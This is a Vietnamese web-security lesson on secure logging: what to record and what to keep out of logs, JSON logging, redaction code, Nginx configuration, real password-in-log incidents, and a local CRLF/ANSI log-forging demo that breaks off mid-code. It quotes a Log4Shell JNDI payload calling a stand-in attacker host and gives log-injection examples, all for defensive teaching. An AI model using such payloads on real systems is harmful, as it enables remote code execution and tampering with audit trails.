<p>Hãy tưởng tượng log bảo mật giống như <strong>hệ thống camera an ninh và sổ trực ban ở cửa kho ngân hàng</strong>. Người bảo vệ bắt buộc phải ghi lại <em>ai</em> đã bước vào, <em>lúc mấy giờ</em>, định mở <em>cánh cửa két nào</em>, và lần quẹt thẻ đó thành công hay bị từ chối. Nhưng thứ mà camera <strong>tuyệt đối không được làm</strong> là phóng cận cảnh bàn phím bấm mã PIN của khách rồi chép nguyên mã PIN đó vào quyển sổ đặt ngay quầy lễ tân. Ghi quá ít thì khi mất trộm bạn mù hoàn toàn, không biết kẻ gian vào lúc nào. Ghi bừa cả những thứ nhạy cảm thì chính quyển sổ log của bạn lại trở thành kho báu cho bất kỳ ai đọc được ổ đĩa máy chủ, log Docker hay bảng điều khiển giám sát.</p>
<p>Chuyện này xảy ra như cơm bữa ở đồ án nhóm trên trường (như SWP391), lúc mới đi thực tập OJT, và cả trên VPS tự vận hành. Nửa đêm trước buổi chấm đồ án, tính năng đăng nhập báo lỗi; một bạn vội nhét <code>console.log('LOGIN BODY:', req.body, req.headers)</code> vào route <code>/login</code> để soi xem frontend gửi gì lên, sửa xong lỗi rồi commit quên xoá dòng đó. Vài tuần sau, toàn bộ mật khẩu dạng chữ thuần, chuỗi <code>Authorization: Bearer …</code> (JWT) và session cookie của người dùng đều nằm lộ thiên trong log Docker, tệp sao lưu hoặc công cụ xem log chung của nhóm.</p>
<p><strong>Nếu sợ lộ dữ liệu quá nên bạn tắt sạch log ở các route đăng nhập và nhạy cảm thì sao?</strong> Khi đó bạn rơi thẳng vào <strong>A09:2025 Security Logging and Alerting Failures</strong>. Vài tháng sau, khi bạn vô tình phát hiện một lỗ hổng trong mã nguồn — hoặc khi có người dùng báo tài khoản bị chiếm — bạn sẽ hoàn toàn không trả lời được: kẻ xấu bắt đầu khai thác từ khi nào, tài khoản nào bị chạm vào, và chúng còn đang ở trong hệ thống hay không. Phòng thủ giúp chặn đòn; còn <em>khả năng quan sát (visibility)</em> mới cho bạn biết hàng rào phòng thủ có thật sự đứng vững hay không.</p>

<div class="note-ct"><strong>Bài học từ sự cố thật của một dự án sinh viên đang chạy production:</strong> Trong một dự án web sinh viên thật, quá trình rà mã nguồn đã phát hiện một lỗi chiếm tài khoản trước (pre-account hijacking) ở luồng gộp đăng nhập OAuth (tài khoản tạo bằng email + mật khẩu nhưng chưa xác thực email vẫn giữ lại mật khẩu cũ sau khi chủ thật của email đăng nhập bằng OAuth). Vì luồng đó chưa được kiểm tra log bảo mật bài bản, sổ sự cố đã phải ghi nhận rất thẳng thắn: <em>"không thấy dấu hiệu bị khai thác (chưa kiểm log)."</em> Cũng trong chính dự án đó, hai bản vá bảo mật khác đã tạo ra đúng kiểu sự kiện bảo mật cực kỳ giá trị cần ghi log rõ ràng: chặn hoàn tất tải tệp trái phép bằng mã <code>403 KEY_NOT_OWNED</code>, và chặn JWT cũ sau khi người dùng đổi mật khẩu bằng mã <code>401 SESSION_REVOKED</code>. Hãy nhớ quy luật này: bạn chỉ có thể khẳng định một lỗ hổng vừa phát hiện <em>đã từng bị khai thác hay chưa</em> nếu ứng dụng của bạn đã ghi log các quyết định bảo mật đó từ trước.</div>

<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Tầng 1 · Cửa ngõ &amp; Request ID</span><span class="lz-v">Nginx sinh <code>$request_id</code> và ghi đè <code>X-Request-Id</code> (hoặc app tự sinh UUID khi không đứng sau proxy tin cậy), đồng thời ghi IP thật của client và đường dẫn đã làm sạch.</span></div>
<div class="lz-layer"><span class="lz-k">Tầng 2 · Sự kiện bảo mật</span><span class="lz-v">Các luồng xác thực, phân quyền, tải tệp và quản trị phát ra sự kiện có tên chuẩn (vd <code>auth.login.failed</code>, <code>storage.complete.denied</code>) kèm ai/làm gì/kết quả.</span></div>
<div class="lz-layer"><span class="lz-k">Tầng 3 · Che dữ liệu &amp; JSON</span><span class="lz-v">Một module logger dùng chung tự động che bí mật, lọc ký tự điều khiển (<code>&#92;r&#92;n</code>, mã ANSI) và đóng gói mỗi sự kiện thành đúng một dòng JSON.</span></div>
<div class="lz-layer"><span class="lz-k">Tầng 4 · Đẩy log &amp; Cảnh báo</span><span class="lz-v">Log đi từ <code>stdout</code> sang kho lưu trữ tập trung chỉ cho ghi thêm (append-only) để luật phát hiện bất thường bật cảnh báo (xem <a href="/courses/web-security/learn?lessonSlug=sec-9-2-phat-hien">Bài 9.2</a>).</span></div>
</div>

<h3>2. Ghi log cái gì — và TUYỆT ĐỐI KHÔNG ghi log cái gì?</h3>
<p>Trước khi viết dòng code ghi log đầu tiên, bạn cần phân biệt rõ 3 nhóm log khác nhau để không trộn rác debug vào bằng chứng điều tra bảo mật:</p>
<ul>
  <li><strong>Access log (nhật ký truy cập)</strong> — thường nằm ở Nginx hoặc HTTP middleware: ghi mọi request HTTP gồm phương thức, đường dẫn sạch, mã trạng thái, thời gian xử lý, IP khách và <code>requestId</code>.</li>
  <li><strong>Application / error log (nhật ký ứng dụng / lỗi)</strong>: ghi sự cố bất thường, timeout cơ sở dữ liệu, lỗi 5xx từ dịch vụ phía sau — đủ thông tin kỹ thuật để lập trình viên sửa lỗi nhưng không lộ bí mật hay stack trace thô cho người dùng.</li>
  <li><strong>Security audit log (nhật ký kiểm toán bảo mật)</strong>: ghi có chủ đích và có cấu trúc mọi quyết định liên quan đến an toàn hệ thống (đăng nhập, đổi mật khẩu, sai MFA, bị chặn quyền 403, đổi vai trò, xoá tài khoản, vi phạm chủ sở hữu tệp).</li>
</ul>
<p>Với log bảo mật, hãy luôn xuất dạng <strong>Structured JSON (log JSON có cấu trúc, chuẩn NDJSON — mỗi dòng vật lý là một đối tượng JSON hợp lệ)</strong>. Log văn bản tự do kiểu <code>User cuong failed login from 1.2.3.4</code> sẽ gãy ngay lập tức khi tên người dùng chứa khoảng trắng hoặc ký tự xuống dòng, và làm bạn cực kỳ vất vả khi muốn đếm số lần 401/403 tăng đột biến ở <a href="/courses/web-security/learn?lessonSlug=sec-9-2-phat-hien">Bài 9.2</a>. Mỗi dòng sự kiện nên giữ bộ trường thống nhất: <code>ts</code> (thời gian UTC chuẩn ISO-8601), <code>level</code> (mức độ), <code>event</code> (tên sự kiện dạng dấu chấm cố định như <code>auth.login.failed</code>), <code>outcome</code> (kết quả: <code>success</code> / <code>failure</code> / <code>denied</code> / <code>error</code>), <code>requestId</code>, <code>actorId</code> (mã người thực hiện), <code>clientIp</code>, <code>method</code>, <code>path</code> và <code>reason</code> (lý do).</p>
<p><strong>Chọn mức log (log level) có chủ đích — không bao giờ bật <code>debug</code> trên production:</strong> Dùng <code>error</code> cho lỗi sập luồng hoặc dịch vụ phía sau chết, <code>warn</code> cho bất thường bảo mật và hành động bị chặn (<code>auth.login.failed</code>, <code>403 KEY_NOT_OWNED</code>, chạm rate limit), và <code>info</code> cho luồng bình thường kèm sự kiện kiểm toán quan trọng (<code>auth.login.success</code>, <code>admin.role.changed</code>). Trên production luôn chạy ở mức <code>info</code> (tuyệt đối không để <code>debug</code> hay <code>trace</code>): chế độ debug vừa làm phình dung lượng/chi phí lưu log vừa rất hay đổ ra payload request, tham số SQL hoặc token vốn chỉ dùng lúc sửa lỗi ở máy cá nhân.</p>

<table>
  <thead>
    <tr>
      <th>Nhóm nghiệp vụ</th>
      <th>PHẢI ghi log (trường an toàn, giàu giá trị điều tra)</th>
      <th>TUYỆT ĐỐI KHÔNG ghi log (và vì sao)</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><strong>Xác thực &amp; MFA</strong></td>
      <td><code>auth.login.success</code>, <code>auth.login.failed</code>, <code>auth.mfa.failed</code>, <code>auth.password.changed</code>, <code>auth.session.revoked</code>, <code>auth.oauth.merged</code> — kèm <code>actorId</code> (hoặc email đã che), <code>reason</code>, <code>clientIp</code>, <code>userAgent</code> (đã cắt ngắn), <code>requestId</code>.</td>
      <td>Mật khẩu chữ thuần, chuỗi băm mật khẩu (password hash), khoá bí mật TOTP MFA, mã OTP dùng một lần, token đặt lại mật khẩu, đường link magic-link. Ai đọc được log sẽ chiếm tài khoản ngay lập tức.</td>
    </tr>
    <tr>
      <td><strong>Phân quyền &amp; IDOR</strong></td>
      <td><code>authz.access.denied</code>, <code>storage.complete.denied</code>, <code>admin.role.changed</code> — kèm <code>actorId</code>, <code>targetResourceId</code>, <code>requiredRole</code>, <code>reason</code> (vd <code>KEY_NOT_OWNED</code>), <code>statusCode: 403</code>.</td>
      <td>Toàn bộ bản ghi CSDL của nạn nhân (vd in nguyên nội dung tài liệu riêng tư hay email của người bị truy cập trái phép vào câu thông báo lỗi 403).</td>
    </tr>
    <tr>
      <td><strong>Header HTTP &amp; URL</strong></td>
      <td>Đường dẫn sạch (<code>/profile</code>), tham số truy vấn không nhạy cảm nằm trong danh sách cho phép (<code>tab=security</code>), <code>requestId</code> đã kiểm hợp lệ, <code>content-length</code>.</td>
      <td>Header <code>Authorization</code> (Bearer JWT, Basic auth), header <code>Cookie</code> và <code>Set-Cookie</code>, <code>X-Api-Key</code>, <code>X-Internal-Token</code>, hoặc tham số bí mật trên URL (<code>?token=</code>, <code>?api_key=</code>, <code>?code=</code>).</td>
    </tr>
    <tr>
      <td><strong>Kiểm dữ liệu vào &amp; lạm dụng</strong></td>
      <td><code>security.input.rejected</code>, <code>security.ratelimit.triggered</code>, <code>upload.type.downgraded</code> — kèm tên luật chặn, tên trường vi phạm, mẫu ngắn đã làm sạch và <code>clientIp</code>.</td>
      <td>Toàn bộ body nặng vài MB (gây tràn ổ đĩa DoS) hoặc chuỗi người dùng thô còn chứa ký tự xuống dòng/mã màu ANSI (gây chèn giả dòng log).</td>
    </tr>
    <tr>
      <td><strong>Thanh toán &amp; PII</strong></td>
      <td><code>payment.transfer.created</code>, <code>payment.webhook.invalid_sig</code> — kèm <code>orderId</code>, <code>amountVnd</code>, <code>currency</code>, <code>actorId</code>, mã trạng thái.</td>
      <td>Số thẻ ngân hàng (PAN), mã CVV, mã PIN, số CCCD, khoá mã hoá riêng (private key), địa chỉ nhà hay số điện thoại đầy đủ nếu không có yêu cầu pháp lý và kiểm soát truy cập riêng.</td>
    </tr>
    <tr>
      <td><strong>Lỗi gọi dịch vụ ngoài</strong></td>
      <td><code>err.name</code>, <code>err.code</code>, <code>err.message</code> đã làm sạch, tên miền + pathname đích (đã bỏ query chứa bí mật) và <code>requestId</code>.</td>
      <td>In nguyên đối tượng lỗi của thư viện gọi HTTP (như <code>err.config.headers</code> của <code>axios</code>), chuỗi kết nối PostgreSQL chứa mật khẩu (<code>postgres://user:pass@...</code>), hoặc <code>process.env</code>.</td>
    </tr>
  </tbody>
</table>

<p><strong>Allowlist đi trước, denylist chỉ là lưới đỡ phía sau:</strong> Đừng bao giờ chỉ dựa vào danh sách cấm (denylist) khớp chuỗi con tên trường như <code>otp</code>, <code>token</code>, <code>key</code>. Kiểu denylist vừa dễ <em>che nhầm</em> các trường vô hại (ví dụ <code>footprint</code> chứa chữ <code>otp</code>) vừa dễ <em>bỏ sót</em> trường nhạy cảm chưa kịp liệt kê (như <code>pin</code>, <code>ssn</code> hay <code>cccd</code>). Lớp phòng thủ chính luôn phải là <strong>danh sách cho phép (allowlist)</strong> chỉ ghi đúng các trường an toàn; bộ che theo denylist chỉ đóng vai trò lưới an toàn thứ hai.</p>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — "Tôi đâu có log <code>req.body</code>, chỉ log <code>req.url</code> với <code>err</code> thôi mà, làm sao lộ bí mật được?"</strong> Có hai đường rò rỉ cực kỳ tinh vi lọt qua giả định này mỗi tuần. Thứ nhất, <code>req.url</code> bao gồm cả phần query string phía sau dấu hỏi: nếu app di động, webhook, callback OAuth hay script cũ gọi tới <code>/profile?api_key=sk_live_...</code> hoặc <code>/reset?token=...</code>, việc log nguyên <code>req.url</code> sẽ đổ thẳng khoá bí mật đó vào cả log Node.js lẫn access log của Nginx. Thứ hai, các thư viện gọi HTTP như <code>axios</code> thường đính kèm toàn bộ cấu hình request gửi đi — bao gồm cả <code>Authorization: Bearer ...</code> và API key — ngay bên trong đối tượng <code>error</code> ném ra khi timeout. Chỉ một dòng <code>logger.error(err)</code> thiếu bộ lọc (serializer) an toàn là đủ làm lộ sạch khoá API chính của backend bạn! (Ở <a href="/courses/web-security/learn?lessonSlug=sec-7-3-docker-ci">Bài 7.3</a> bạn đã thấy bí mật lộ trong log CI và Docker build; log lúc ứng dụng đang chạy cũng đòi hỏi kỷ luật y hệt.)</p></div>

<p><strong>Làm sạch luôn cả access log của Nginx:</strong> Định dạng <code>combined</code> mặc định của Nginx ghi biến <code>$request</code> (chứa nguyên cả chuỗi truy vấn <code>$args</code>, vd <code>GET /reset?token=... HTTP/1.1</code>). Vì vậy dù Node.js đã che URL, Nginx vẫn ghi thẳng mọi bí mật trên query string xuống ổ đĩa trừ khi bạn định nghĩa <code>log_format</code> riêng dùng <code>$request_method</code> và <code>$uri</code> (chỉ đường dẫn sạch, bỏ <code>$args</code>) kèm <code>escape=json</code> (đoạn cấu hình minh hoạ — không chạy trong bài):</p>
<pre><code class="language-text"><span class="tok-comment"># Minh hoạ nginx.conf: ghi $uri (bỏ $args) thay cho $request, và đính kèm $request_id</span>
log_format sec_json escape=json '{"ts":"$time_iso8601","requestId":"$request_id","ip":"$remote_addr","method":"$request_method","path":"$uri","status":$status}';
access_log /var/log/nginx/access.log sec_json;</code></pre>

<h3>3. Góc kẻ xấu: những sự cố thật khi log tự làm lộ mật khẩu hoặc bị chiếm quyền</h3>
<p>Lỗi ghi log không phải chuyện lý thuyết sách vở — ngay cả những đội ngũ kỹ sư hàng đầu thế giới cũng từng phải công bố sự cố thật:</p>
<ul>
  <li><strong>Twitter (tháng 5/2018 — <code>CWE-532</code>, ghi mật khẩu chữ thuần vào log nội bộ):</strong> Trên blog chính thức tháng 5/2018, Twitter công bố một lỗi trong quy trình băm mật khẩu đã khiến mật khẩu dạng văn bản thuần (plaintext) của người dùng bị ghi ra tệp log nội bộ <em>trước khi</em> quá trình băm hoàn tất. Dù Twitter cho biết không thấy dấu hiệu bị đánh cắp hay lạm dụng, họ vẫn phải phát thông báo tới toàn bộ người dùng khuyên đổi mật khẩu — cho thấy cái giá của một đường log không được che đắt đến mức nào.</li>
  <li><strong>Facebook / Meta (tháng 3–4/2019 — <code>CWE-532</code>, hàng trăm triệu mật khẩu nằm đọc được trong log):</strong> Tháng 3/2019 trên Facebook Newsroom, Facebook thừa nhận hàng trăm triệu mật khẩu Facebook Lite và hàng chục triệu mật khẩu Facebook — cùng với (theo bản cập nhật tháng 4/2019, điều chỉnh tăng từ ước tính hàng chục nghìn ban đầu) hàng triệu mật khẩu Instagram — đã bị lưu ở dạng đọc được trong các tệp log nội bộ mà nhân viên công ty có thể tra cứu. Một lần nữa, nguyên nhân không nằm ở thuật toán băm trong CSDL — mà nằm ở chỗ log ghi nhầm dữ liệu nhạy cảm trên đường xử lý.</li>
  <li><strong>Log4Shell — Apache Log4j2 (<code>CVE-2021-44228</code>, tháng 12/2021, điểm CVSS 10.0):</strong> Lỗ hổng liên quan tới ghi log nổi tiếng nhất lịch sử phần mềm. Thư viện ghi log Java Apache Log4j2 cho phép đánh giá biểu thức tra cứu (lookup) nằm ngay trong chuỗi cần ghi log. Khi một ứng dụng ghi lại header HTTP do người dùng gửi như <code>User-Agent: &#36;{jndi:ldap://attacker.example/exploit}</code>, Log4j2 tự động thực thi biểu thức đó, kết nối ra máy chủ LDAP của kẻ tấn công và nạp mã từ xa — biến đúng một dòng ghi log bình thường thành <strong>thực thi mã từ xa (RCE — Remote Code Execution)</strong>.</li>
  <li><strong>Log Injection / CRLF Log Forging (<code>CWE-117</code> — chèn giả dòng log):</strong> Ngay cả với Node.js (không có cơ chế JNDI như Log4j2), nếu bạn nối trực tiếp chuỗi người dùng vào log văn bản thuần, kẻ xấu có thể chèn ký tự xuống dòng (<code>&#92;r&#92;n</code> — Carriage Return + Line Feed) để tự đẻ ra dòng log giả (ví dụ giả mạo <code>auth_success user=admin</code>), làm hỏng bộ phân tích log, hoặc nhét mã điều khiển terminal ANSI (<code>&#92;x1b[...</code>) làm rối màn hình quản trị viên đang chạy <code>tail -f</code>.</li>
</ul>

<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Mối đe doạ A — Rò rỉ dữ liệu nhạy cảm vào log (CWE-532)</div><div class="lz-nsub">Kẻ tấn công (hoặc nhân viên có quyền đọc log / bên lưu trữ log bị xâm nhập) đọc được mật khẩu, JWT, cookie hay API key từ ổ đĩa, log Docker hoặc SIEM. <strong>Cách phòng:</strong> danh sách trường cho phép (allowlist) + che đệ quy (deep redaction) + test CI tự động.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Mối đe doạ B — Chèn giả dòng log (Log Injection — CWE-117)</div><div class="lz-nsub">Kẻ xấu nhét <code>&#92;r&#92;n</code> hoặc mã ANSI vào username/header để giả mạo dòng log hoặc xoá nhoà dấu vết trong log dạng văn bản. <strong>Cách phòng:</strong> lọc sạch ký tự điều khiển + xuất JSON một dòng (<code>JSON.stringify</code>).</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Mối đe doạ C — Bộ ghi log tự thực thi cú pháp (nhóm Log4Shell)</div><div class="lz-nsub">Thư viện log diễn giải cú pháp đặc biệt bên trong dữ liệu người dùng. <strong>Cách phòng:</strong> cập nhật thư viện log (Log4j2 ≥ 2.17.1 trên Java 8+ / Logback), luôn truyền dữ liệu người dùng như giá trị trường dữ liệu, không ghép vào chuỗi định dạng.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Mối đe doạ D — Làm tràn ổ đĩa &amp; xoá dấu vết log</div><div class="lz-nsub">Kẻ xấu bắn chuỗi khổng lồ làm đầy ổ đĩa VPS (DoS) hoặc xoá <code>/var/log</code> sau khi chiếm quyền. <strong>Cách phòng:</strong> cắt ngắn độ dài chuỗi, giới hạn vòng quay log Docker, và đẩy log ra máy chủ lưu trữ riêng chỉ cho ghi thêm.</div></div></div>
</div>

<h3>4. Thấy tận mắt và vá trên máy mình: lộ bí mật vs. che đệ quy (Demo 1)</h3>
<div class="callout warn"><strong>Nguyên tắc đạo đức &amp; an toàn:</strong> Mọi bài tái hiện rò rỉ log và chèn giả dòng log trong bài này chỉ chạy trên máy chủ thử nghiệm do chính bạn bật ở địa chỉ cục bộ <code>127.0.0.1</code> (các cổng <code>18591–18593</code>). Tuyệt đối không gửi payload thử nghiệm tới bất kỳ hệ thống nào không phải của mình hoặc chưa có phép bằng văn bản.</div>
<p>Hãy tự mắt kiểm chứng một backend kiểu Express bình thường có thể làm lộ <strong>6 loại bí mật khác nhau</strong> chỉ sau 3 request quen thuộc như thế nào — rồi xây một bộ logger JSON không cần cài thêm gói ngoài, kết hợp <strong>danh sách trường cho phép (allowlist) + che đệ quy (deep redaction)</strong> để chặn sạch cả mật khẩu lồng sâu trong object, bí mật trên query string lẫn lỗi HTTP client.</p>
<p><strong>Giải thích nhanh cú pháp JS (<code>WeakSet</code>):</strong> Khi viết hàm đệ quy duyệt mọi thuộc tính con của object để che bí mật, nếu gặp tham chiếu vòng (circular reference — object trỏ ngược về chính nó, rất hay gặp ở đối tượng <code>req</code> hoặc lỗi Node.js), hàm sẽ tràn ngăn xếp (<code>Maximum call stack size exceeded</code>). Tham số <code>seen = new WeakSet()</code> lưu dấu những object đã đi qua (<code>seen.has(obj)</code> ⇒ trả <code>'[CIRCULAR]'</code>, chưa có thì <code>seen.add(obj)</code>) mà không gây rò rỉ bộ nhớ.</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-9-1-log/01-leaky-vs-redacted-app.mjs</span>
<span class="tok-comment">// Demo 1: Đối chiếu logger in bừa (lộ dữ liệu) với logger JSON có che đệ quy</span>
<span class="tok-comment">// chạy thật trên máy chủ HTTP cục bộ 127.0.0.1 (không cần cài gói ngoài).</span>
import http from 'node:http';
import crypto from 'node:crypto';

const PORT = 18591;

const SENSITIVE_KEY_PARTS = [
  'password', 'passwd', 'secret', 'token', 'authorization',
  'cookie', 'setcookie', 'apikey', 'sessionid', 'otp',
  'cvv', 'creditcard', 'privatekey',
];

function isSensitiveKey(key) {
  const norm = String(key).toLowerCase().replace(/[-_&#92;s]/g, '');
  return SENSITIVE_KEY_PARTS.some((part) =&gt; norm.includes(part));
}

function redactString(value) {
  return String(value)
    <span class="tok-comment">// Che Bearer token và chuỗi có hình dạng JWT (eyJ...)</span>
    .replace(/Bearer&#92;s+[A-Za-z0-9&#92;-._~+/]+=*/gi, 'Bearer [REDACTED]')
    .replace(/&#92;beyJ[A-Za-z0-9_-]{8,}&#92;.[A-Za-z0-9_-]{8,}&#92;.[A-Za-z0-9_-]{4,}&#92;b/g, '[REDACTED_JWT]')
    <span class="tok-comment">// Che tiền tố khoá API quen thuộc (vd sk_live_..., ghp_...)</span>
    .replace(/&#92;b(sk_live_|sk_test_|pk_live_|ghp_)[A-Za-z0-9_-]{6,}&#92;b/g, '$1[REDACTED]')
    <span class="tok-comment">// Che giá trị tham số bí mật trong URL (liệt kê tên khớp đúng; Thực hành #2 sẽ nâng cấp cho tên ghép như reset_token)</span>
    .replace(/([?&amp;](?:api_key|apikey|token|access_token|secret|password|sig)=)([^&amp;#&#92;s]+)/gi, '$1[REDACTED]');
}

function maskEmail(email) {
  const s = String(email || '');
  const at = s.indexOf('@');
  if (at &lt;= 0) return '[REDACTED_EMAIL]';
  return &#96;&#36;{s[0]}***&#36;{s.slice(at)}&#96;;
}

function redactDeep(value, seen = new WeakSet()) {
  if (value === null || value === undefined) return value;
  if (typeof value === 'string') return redactString(value);
  if (typeof value !== 'object') return value;
  if (seen.has(value)) return '[CIRCULAR]';
  seen.add(value);

  if (Array.isArray(value)) return value.map((item) =&gt; redactDeep(item, seen));

  const clean = {};
  for (const [k, v] of Object.entries(value)) {
    if (isSensitiveKey(k)) {
      clean[k] = '[REDACTED]';
    } else if (k.toLowerCase() === 'email' &amp;&amp; typeof v === 'string') {
      clean[k] = maskEmail(v);
    } else {
      clean[k] = redactDeep(v, seen);
    }
  }
  return clean;
}

function sanitizeUrlPath(rawUrl) {
  const parsed = new URL(rawUrl, 'http://127.0.0.1');
  const redactedParams = [];
  for (const [k, v] of parsed.searchParams.entries()) {
    redactedParams.push(&#96;&#36;{k}=&#36;{isSensitiveKey(k) ? '[REDACTED]' : redactString(v)}&#96;);
  }
  return redactedParams.length &gt; 0
    ? &#96;&#36;{parsed.pathname}?&#36;{redactedParams.join('&amp;')}&#96;
    : parsed.pathname;
}
<span class="tok-comment">// Toàn bộ mã máy chủ + 3 lệnh fetch chạy thật nằm tại chay/sec-9-1-log/01-leaky-vs-redacted-app.mjs</span></code></pre>

<p>Chạy <code>node chay/sec-9-1-log/01-leaky-vs-redacted-app.mjs</code> và so sánh trực tiếp hai phần output thật dưới đây:</p>
<div class="out">=== MODE: VULNERABLE ===
[VULN-LOG] POST /login headers={} body={"email":"cuong@fpt.edu.vn","password":"SuperSecretPassword!2026","mfa":{"otpCode":"482910"}}
[VULN-LOG] GET /profile?api_key=sk_live_9876543210abcdef&amp;tab=security headers={"authorization":"Bearer eyJhbGciOiJIUzI1NiJ9.dXNlcl8xMDQy.c2lnbmF0dXJlMTIz","cookie":"sid=sess_live_abc123xyz; theme=dark"} body={}
[VULN-LOG] POST /transfer headers={} body={"toAccount":"acc_2088","amountVnd":500000}
[VULN-ERR] {"message":"Payment gateway timeout","code":"ETIMEDOUT","config":{"url":"https://payments.internal/charge?api_key=sk_live_FAKE_gateway_998877","headers":{"Authorization":"Bearer eyJhbGciOiJIUzI1NiJ9.c3ViOnBheQ.c2lnMTIzNA"}}}

=== MODE: SAFE_REDACTED ===
{"ts":"2026-12-01T07:10:00.000Z","level":"warn","event":"auth.login.failed","requestId":"req_1d5a3645aab2","method":"POST","path":"/login","clientIp":"127.0.0.1","latencyMs":1,"outcome":"failure","reason":"INVALID_CREDENTIALS","actorEmailMasked":"c***@fpt.edu.vn","meta":{"receivedBodyPreview":{"email":"c***@fpt.edu.vn","password":"[REDACTED]","mfa":{"otpCode":"[REDACTED]"}}}}
{"ts":"2026-12-01T07:10:00.000Z","level":"info","event":"account.profile.read","requestId":"req_6bff2df04853","method":"GET","path":"/profile?api_key=[REDACTED]&amp;tab=security","clientIp":"127.0.0.1","latencyMs":0,"outcome":"success","actorId":"usr_1042","headersSample":{"authorization":"[REDACTED]","cookie":"[REDACTED]"}}
{"ts":"2026-12-01T07:10:00.000Z","level":"error","event":"payment.transfer.upstream_error","requestId":"req_fd487d426f89","method":"POST","path":"/transfer","clientIp":"127.0.0.1","latencyMs":0,"outcome":"error","actorId":"usr_1042","amountVnd":500000,"errCode":"ETIMEDOUT","errMessage":"Payment gateway timeout","upstreamUrl":"https://payments.internal/charge?api_key=[REDACTED]"}</div>

<p>Đọc kỹ hai khối output trên. Ở chế độ <code>VULNERABLE</code>, chỉ 3 request thường ngày đã làm lộ sạch 6 loại bí mật: mật khẩu chữ thuần, mã OTP lồng bên trong <code>mfa.otpCode</code>, API key trên query string, Bearer JWT, session cookie <code>sid=...</code>, và cả bí mật gọi cổng thanh toán bên trong <code>[VULN-ERR]</code>. Sang chế độ <code>SAFE_REDACTED</code>, <strong>mọi bí mật đều bị biến thành <code>[REDACTED]</code></strong>, email được che còn <code>c***@fpt.edu.vn</code>, tham số vô hại <code>tab=security</code> vẫn được giữ lại để debug, và mỗi dòng đều là JSON hợp lệ có tên sự kiện <code>event</code> cùng <code>requestId</code> rõ ràng.</p>
<p><strong>Lưu ý quan trọng về <code>isSensitiveKey</code>:</strong> Vì <code>isSensitiveKey</code> khớp chuỗi con theo kiểu denylist (<code>otp</code>, <code>token</code>, <code>key</code>), nó vừa có thể che nhầm các trường vô hại (vd <code>footprint</code> chứa <code>otp</code>, <code>keyboard</code> chứa <code>key</code>) vừa có thể bỏ sót các trường nhạy cảm chưa có trong danh sách (như <code>pin</code>, <code>ssn</code> hay <code>cccd</code>). Vì thế bộ che kiểu denylist chỉ là <strong>lưới an toàn thứ hai</strong>; lớp phòng thủ chính luôn là danh sách cho phép (allowlist) như nguyên tắc vàng bên dưới.</p>

<p>Trong dự án Express + TypeScript thực tế, bạn không cần tự viết lại cả thư viện ghi log production — thư viện chuẩn ngành như <strong>Pino</strong> (<code>pino</code> + <code>pino-http</code>) đã tích hợp sẵn cơ chế <code>redact</code> chạy rất nhanh theo đường dẫn trường (đoạn minh hoạ dưới đây không chạy trong bài; cùng hành vi với Demo 1 ở trên):</p>
<pre><code class="language-javascript"><span class="tok-comment">// Minh hoạ cấu hình Express + Pino (đoạn này không chạy trong bài; cùng hành vi với Demo 1 ở trên)</span>
import pino from 'pino';

export const logger = pino({
  level: process.env.LOG_LEVEL || 'info',
  <span class="tok-comment">// Che dữ liệu tập trung, tự động áp dụng cho MỌI lời gọi logger trong toàn dự án</span>
  redact: {
    paths: [
      'req.headers.authorization',
      'req.headers.cookie',
      'res.headers["set-cookie"]',
      '*.password',
      '*.*.password',
      '*.token',
      '*.refreshToken',
      '*.otpCode',
      'err.config.headers.Authorization',
    ],
    censor: '[REDACTED]',
  },
  <span class="tok-comment">// Bộ trích xuất lỗi an toàn: tuyệt đối không in nguyên object config của axios/HTTP client</span>
  serializers: {
    err: (e) =&gt; ({ type: e.name, code: e.code, message: e.message }),
  },
});</code></pre>
<div class="callout ok"><strong>Nguyên tắc vàng phòng thủ nhiều lớp:</strong> Bước 1 là dùng <strong>danh sách cho phép (allowlist)</strong> — chỉ truyền đúng vài trường an toàn bạn chọn vào <code>logger.info(...)</code>, không bao giờ ném nguyên <code>req.body</code> hay <code>req.headers</code> vào log; bước 2 vẫn bật sẵn <strong>che tập trung (central redaction)</strong> làm lưới đỡ an toàn phòng khi đồng đội vội vá lỗi lúc nửa đêm lỡ tay truyền nhầm biến.</div>

<h3>5. Khai thác và vá trên máy mình: chèn giả dòng log bằng CRLF và mã ANSI (Demo 2)</h3>
<p>Hãy hình dung lại quyển sổ trực ban bằng giấy ở sảnh toà nhà. Kẻ gian ký tên mình là <code>guest</code>, rồi cố tình xuống dòng mới viết tiếp bằng nét chữ y hệt bảo vệ: <code>07:15 [INFO] auth_success user=admin role=SUPERADMIN</code>. Sau này ai mở sổ ra xem lướt qua cũng tưởng tài khoản quản trị vừa đăng nhập thành công. Đó chính là kỹ thuật <strong>Log Injection / CRLF Log Forging (<code>CWE-117</code> — chèn giả dòng log)</strong>.</p>
<p>Ở Demo 2, ta dựng máy chủ cục bộ ở <code>127.0.0.1:18592</code> và gửi đúng <strong>2 request</strong>: request thứ nhất giấu hai dòng log giả nối bằng <code>&#92;r&#92;n</code> trong trường <code>username</code>; request thứ hai nhét mã đổi màu terminal ANSI (<code>&#92;x1b[31m</code>) kèm chuỗi rác dài 200 ký tự để minh hoạ trò làm phình log (log flooding).</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-9-1-log/02-log-injection-forging.mjs</span>
<span class="tok-comment">// Demo 2: Tái hiện CWE-117 (chèn giả dòng log CRLF + mã ANSI) rồi vá bằng lọc ký tự + JSON.</span>
function sanitizeLogField(value, maxLen = 120) {
  const str = String(value ?? '')
    <span class="tok-comment">// Gỡ bỏ chuỗi điều khiển màu/con trỏ terminal ANSI</span>
    .replace(/&#92;x1b&#92;[[0-9;]*[A-Za-z]/g, '')
    <span class="tok-comment">// Thay CR, LF, TAB, ký tự điều khiển C0/DEL và ký tự xuống dòng Unicode (NEL U+0085, LS U+2028, PS U+2029)</span>
